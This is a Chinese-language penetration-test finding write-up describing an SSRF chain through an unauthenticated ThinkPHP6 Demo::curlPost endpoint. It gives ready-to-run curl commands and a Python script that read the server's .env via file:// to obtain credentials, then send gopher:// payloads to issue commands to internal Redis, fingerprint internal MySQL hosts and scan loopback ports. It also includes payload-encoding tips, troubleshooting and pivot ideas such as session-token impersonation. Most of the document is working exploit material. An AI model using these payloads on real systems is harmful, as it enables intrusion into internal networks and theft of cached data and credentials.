# ThinkPHP6 Demo::curlPost 非预期 gopher:// → 内网 Redis（认证后读全量缓存）

> 同类条目对照：本条目是**协议转发面（gopher）**；同端点 `file://` 任意文件读取见
> `thinkphp6-demo-curlpost-unauth-file-scheme-arbitrary-file-re`（.env/源码泄露），
> 两者共用同一个 public action，本条是它把「文件读取」升级成「内网数据面读写」的那一半。
> task#36 finding#439 是对两条合并场景的复核，新增证据见 §10；
> finding#444 补充了 gopher 打本机回环 HTTP 的证据，见 §11。

## 0. 一句话原理
生产残留调试控制器 `app\controller\Demo` 的方法 `curlPost($url, $header, $data)` 是 **public、无鉴权**，
内部用 curl 请求 `$url` 且**未限制协议**。于是：

1. `url=file:///home/<user>/.env` → 服务器本地文件进响应体，拿到内网 Redis 口令；
2. `url=gopher://<内网IP>:6379/_<URL编码的Redis命令>` → curl 把解码后的原始字节流写进 Redis 的 TCP 端口，
   返回的 RESP 原样落进 HTTP body。等于给内网 Redis 开了一个无认证的命令通道。

不需要账号、Cookie、CSRF，也不需要任何口令字典 —— 口令来自目标自己的 .env。

## 1. 前置条件
- `/Demo/curlPost` 对外可达（ThinkPHP 默认「控制器/方法」路由；比对 `/Demo/zzz` 是否 404）。
- 方法签名要求**同时**传 `url`、`header[]`、`data` 三个参数；缺 `header[]`/`data` 时部分实现不执行或返回空 body。
- 服务端 PHP 的 curl 扩展可用，未在 `disable_functions` 禁止，且未设 `CURLOPT_PROTOCOLS` 白名单
  （若只白名单 http/https，`file://` 与 `gopher://` 会报 `Protocol "gopher" not supported`）。
- 目标主机能到内网 Redis 的 6379（同一 VPC/内网段；本环境 Redis 在 192.168.100.206:6379，
  站点在公网，说明出网无 ACL 限制）。
- Redis 已设口令（`requirepass`）时可从 .env 取；无口令则 AUTH 可省，直接 PING。

## 2. 完整复现链（三步，全部只读优先）

```bash
T=http://<HOST>          # 有系统代理务必 --noproxy '*'；-g 必加（[] 会被展开成通配符）

# ① 阴性对照：确认这个 action 真实存在，不是统一兜底页/SPA 回落
curl -g -sS -o /dev/null -w '%{http_code}\n' "$T/Demo/zzz"
# 期望 404 且 body 含：<h1>方法不存在:app\controller\Demo->zzz()</h1>

# ② 同端点 file:// 读配置，取内网 Redis 口令
curl -g -sS "$T/Demo/curlPost?url=file:///home/<user>/.env&header[]=X-Test:%20a&data=abc"
# 200 / 约 400B，形如：
#   [DATABASE] hostname=<REDIS_IP>  username=root  password=<REDACTED>
#   [PROJECT]  redis_host=<REDIS_IP>  redis_password=<REDACTED>

# ③ gopher 打 Redis：AUTH → PING → QUIT
curl -g -sS "$T/Demo/curlPost?url=gopher://<REDIS_IP>:6379/_AUTH%20<REDIS_PASS>%0D%0APING%0D%0AQUIT%0D%0A&header[]=X-Test:%20a&data=x"
# 200，HTTP body 里出现 Redis 原始 RESP：
#   +OK        ← AUTH 成功
#   +PONG      ← PING
#   +OK        ← QUIT
# 页面尾部可能还有框架调试块 think_page_trace，忽略即可。

# ④ 情报面（仍只读）：版本 / 配置 / key 规模
curl -g -sS "$T/Demo/curlPost?url=gopher://<REDIS_IP>:6379/_AUTH%20<REDIS_PASS>%0D%0AINFO%20server%0D%0ADBSIZE%0D%0AQUIT%0D%0A&header[]=X-Test:%20a&data=x"
# redis_version:7.2.3
# os:Linux 3.10.0-1160.el7.x86_64  x86_64
# process_id:1229
# config_file:/etc/redis/redis.conf
# db0:keys=... / DBSIZE => :106204
```

Python 版（推荐：shell 会吃掉 `%`/`&`/`[]`，requests 自动编码更稳）：

```python
import requests, urllib.parse

T = "http://<HOST>"
RHOST, RPORT, RPASS = "<REDIS_IP>", 6379, "<REDIS_PASS>"

def gopher(lines, host=RHOST, port=RPORT):
    body = "".join(l + "\r\n" for l in lines)          # Redis inline 命令，CRLF 结尾
    return "gopher://%s:%d/_%s" % (host, port, urllib.parse.quote(body, safe=""))

s = requests.Session(); s.trust_env = False            # 不吃系统代理，防落到 CDN 假阴性

# 认证 + 存活
r = s.get(T + "/Demo/curlPost",
          params={"url": gopher(["AUTH " + RPASS, "PING", "QUIT"]),
                  "header[]": "X-Test: a", "data": "x"}, timeout=15)
print(r.status_code, len(r.text)); print(r.text[:400])  # 期望 200 且含 +OK/+PONG

# 只读情报：版本 + 规模 + 是否禁用模块
r = s.get(T + "/Demo/curlPost",
          params={"url": gopher(["AUTH " + RPASS, "INFO server", "DBSIZE", "MODULE LIST", "QUIT"]),
                  "header[]": "X-Test: a", "data": "x"}, timeout=15)
print(r.text[:2000])
```

## 3. gopher 载荷格式（最容易做错的地方）
- 形态固定：`gopher://<host>:<port>/_<payload>`，`_` 之后整段必须是 **URL 编码后的原始字节**。
- Redis 走 inline 命令模式：`AUTH <pass>\r\nPING\r\nQUIT\r\n`；
  → URL 里空格写 `%20`，换行写 `%0D%0A`，**最后一条命令后也要有 `%0D%0A`**，否则 Redis 等不到整行、无回显。
- 口令里若含 `<` `>` `"` `'` `&` `#` 等，必须一并百分号编码（否则被 URL 语义截断）。
- 一条 gopher 请求即一次 TCP 会话：AUTH 之后可以把多条命令串在一起，但不能跨请求保持登录态。
- 只读优先顺序：`AUTH → PING → INFO server → DBSIZE → MODULE LIST → SCAN 0 COUNT 10`。

## 4. 判据
成立需同时满足：
1. `/Demo/zzz` 返回 404「方法不存在」，排除兜底页；
2. gopher 回显含 `+OK`（AUTH）与 `+PONG`（PING），而不是 `-WRONGPASS` / `-NOAUTH`；
3. `INFO server` 回真实运行参数（redis_version / config_file / process_id），且换一个不存在的内网端口
   时 body 变成 curl 错误或无输出（证明是服务端真实出网，而非固定回显）。

## 5. 实测形态（本环境，值已脱敏）
- `.env`：200 / 393B，`[DATABASE] hostname=192.168.100.206`、`[PROJECT] redis_host=192.168.100.206`、
  口令两枚均 `<REDACTED>`。
- AUTH/PING：`+OK\r\n+PONG\r\n+OK`。
- `INFO server`：`redis_version:7.2.3`、`os:Linux 3.10.0-1160.el7.x86_64`、`process_id:1229`、
  `config_file:/etc/redis/redis.conf`、`dir:/var/lib/redis`。
- `DBSIZE`：`:106204`（十万级 key 的生产缓存）。
- `MODULE LIST`：可正常返回（未禁用 MODULE 命令）。

## 6. 已证否 / 边界（别重复踩）
1. **RDB / 脚本驻留入口 落马被 Redis 7 protected config 拦死**：
   `CONFIG SET dir /tmp` → `-ERR can't set protected config`；
   `CONFIG SET dbfilename ...` 同理。Redis ≥7 把 `dir`/`dbfilename`/`appendonly` 等列为 protected，
   无法从远端改落盘路径 → 「CONFIG SET dir + SET key + SAVE」这条经典链在本版本不成立。
2. **主从复制（REPLICAOF/SLAVEOF）拿命令执行未做，且不要在生产随手做**：
   全量同步会 `FLUSHALL` 对端数据面，本环境 106204 个 key 会被清空；
   且需要我们能提供一个 Redis 实例/socket 回连目标——评估成本高、破坏性大，未验证。
3. **MODULE LOAD 不通**：MODULE LIST 可用不代表能加载，需要先把 `.so` 落到目标文件系统可控路径，
   而落盘路径已被 protected config 挡住，两步互相锁死。
4. 因此本条在本环境的确定性收益是「**非预期数据库（缓存）读写**」，
   **不是**「服务器命令执行」；追命令执行应转其它面（上传/文件写入原语 + 已知绝对路径）。

## 7. 失败常见原因（逐条排查）
1. `%0D%0A` 被二次编码/丢失 → Redis 收到一行垃圾，回 `-ERR unknown command` 或 `-ERR Protocol error`；
2. 少了末尾 CRLF → Redis 缓冲命令不执行，HTTP body 里只有 `+OK`（AUTH）没有 `+PONG`；
3. 空格没编码成 `%20` → curl 把 URL 在空格处截断，gopher 躯干不全；
4. 口令含特殊字符未编码 → `-WRONGPASS`，与「口令错」混淆，重编码后再判；
5. 忘了 `-g` → `header[]` 的 `[]` 被 curl 当通配符，请求根本没发对；
6. 有系统代理 → 落到 CDN/前置返回首页（假阴性），加 `--noproxy '*'` 或 `trust_env=False`；
7. 6379 不通 → HTTP body 里是 `curl: (7) Failed to connect`，说明内网段/防火墙不通，换端口/换目标；
8. PHP 侧设了 `CURLOPT_PROTOCOLS`（只 http/https）→ 报 `Protocol "gopher" not supported`，
   此时只能当纯 http 探针用；
9. Redis 6+ ACL 关闭了 default 用户或要求用户名 → `-NOAUTH`/`-WRONGPASS`，
   试 `AUTH default <pass>`，或 .env 里另有 username 字段；
10. 路由大小写/后缀不同 → 试 `/Demo/curlpost`、`/demo/curlPost`、`?s=Demo/curlPost`；
11. 只传 `url` 不传 `header[]`/`data` → 方法签名三参必填，直接不执行/空 body。

## 8. 横向用法
- 同一 gopher 原语可打内网任意文本协议：MySQL(3306)、Memcached(11211)、SMTP(25)、
  FastCGI(9000，需二进制帧)、HTTP 内网后台（`GET / HTTP/1.1` + Host）、本机回环服务（见 §11）。
- 只读侦察优先：先 `INFO`/`DBSIZE`/`SCAN`，确认是不是生产库、有没有会话 token/订单数据，
  再决定索取范围；不要一上来 `KEYS *`（大库会阻塞）。
- 拿到 Redis 里的 session/token 后，可回到 Web 面做身份冒用（本条未展开）。

## 9. 脱敏说明
正文中 Redis 口令、MySQL 口令、内网主机地址均已替换/泛化为 `<REDIS_PASS>` / `<REDACTED>` / `<REDIS_IP>`
（本环境实际为 192.168.100.206，属目标内网资产，复现时按现场 .env 取值）。凭据原值不写入任何文件或工单。

## 10. 同一 gopher 原语横向到内网 MySQL（task#36 / finding#439 补充实测）
- 请求：`GET /Demo/curlPost?url=gopher://<MYSQL_IP>:3306/_&header[]=X-Test:%20a&data=x`
  （躯干留空即可，curl 建连后目标先发握手包）。
- 回显：HTTP 200，body 是 MySQL 服务端开包（原始二进制，混有可读版本串）。
  实测 `192.168.100.141:3306` → `5.7.31-log`；`192.168.100.198:3306` → `8.0.44`。
- 阴性对照：同一请求打 `192.168.100.253:3306` → HTTP 500 / 空 body（连不上）。
  这一对照是**证明「服务端真实出网」最便宜的判据**，不需要任何口令。
- 用途：拿到 `config/database.php` 里的内网/云 MySQL 账号清单后，先用此原语确认哪些 IP:PORT
  真实可达、跑的是什么版本；再用 gopher 自行拼 MySQL 协议帧做认证查询（要手搓 handshake/鉴权帧，
  比 Redis 繁琐，本环境只做到握手指纹，未走查询）。
- 注意：MySQL 握手是二进制，同一条 gopher 请求只能承载一次建连；不要用 `%0D%0A` 收尾去「发命令」，
  那是 Redis inline 的写法。

## 11. 同一 gopher 原语打本机回环 HTTP（task#36 / finding#444 补充实测）
gopher 不只打 Redis/MySQL，躯干换成明文 HTTP 请求行即可让**服务器自己**去请求 127.0.0.1:<port>，
把回环上绑定在 localhost 的服务响应原样带回来 —— 这是绕过「反代只对外开 80」看内网 HTTP 面板最直接的一手。

```bash
# 打本机 80：注意 HTTP/1.0 的 '/' 要编码为 %2F，请求行与空行各一个 %0d%0a
curl -g -sS "http://<HOST>/Demo/curlPost?url=gopher://127.0.0.1:80/_GET%20%2F%20HTTP%2F1.0%0d%0a%0d%0a&header[]=X-Test:%20a&data=x"
```

- 实测回显（200）：body 为服务器侧 127.0.0.1:80 的原始响应
  `HTTP/1.1 403 Forbidden` + `Server: openresty/1.21.4.3`（内层 nginx 对空 Host 的默认拒绝），
  说明「公网 openresty → 本机 127.0.0.1:80 openresty」是两层同一套 nginx，内层可用 Host 头再试。
- 带 Host 头的判读：躯干写成 `GET %2F HTTP%2F1.1%0d%0aHost:%20localhost%0d%0aConnection:%20close%0d%0a%0d%0a`，
  比空 Host 更容易命中 vhost 默认站点；内层若是其它面板（宝塔/phpmyadmin/actuator），body 里会直接露出标题与版本。
- 端口扫描式用法：固定躯干，只改 port（80/8080/9000/6379/3306/2375/8500/9200/15672…），
  判据是「有 HTTP 状态行/协议字节 → 开放；`curl: (7) Failed to connect` 或 500 空 body → 关闭」。
  这是不依赖任何外网扫描器的**服务器侧端口可达性**判定，且流量不过我们的出口。
- 失败常见原因同上 §7：躯干未整体编码（空格/`/`/换行）、末尾缺空行、`-g` 漏加、系统代理劫持。

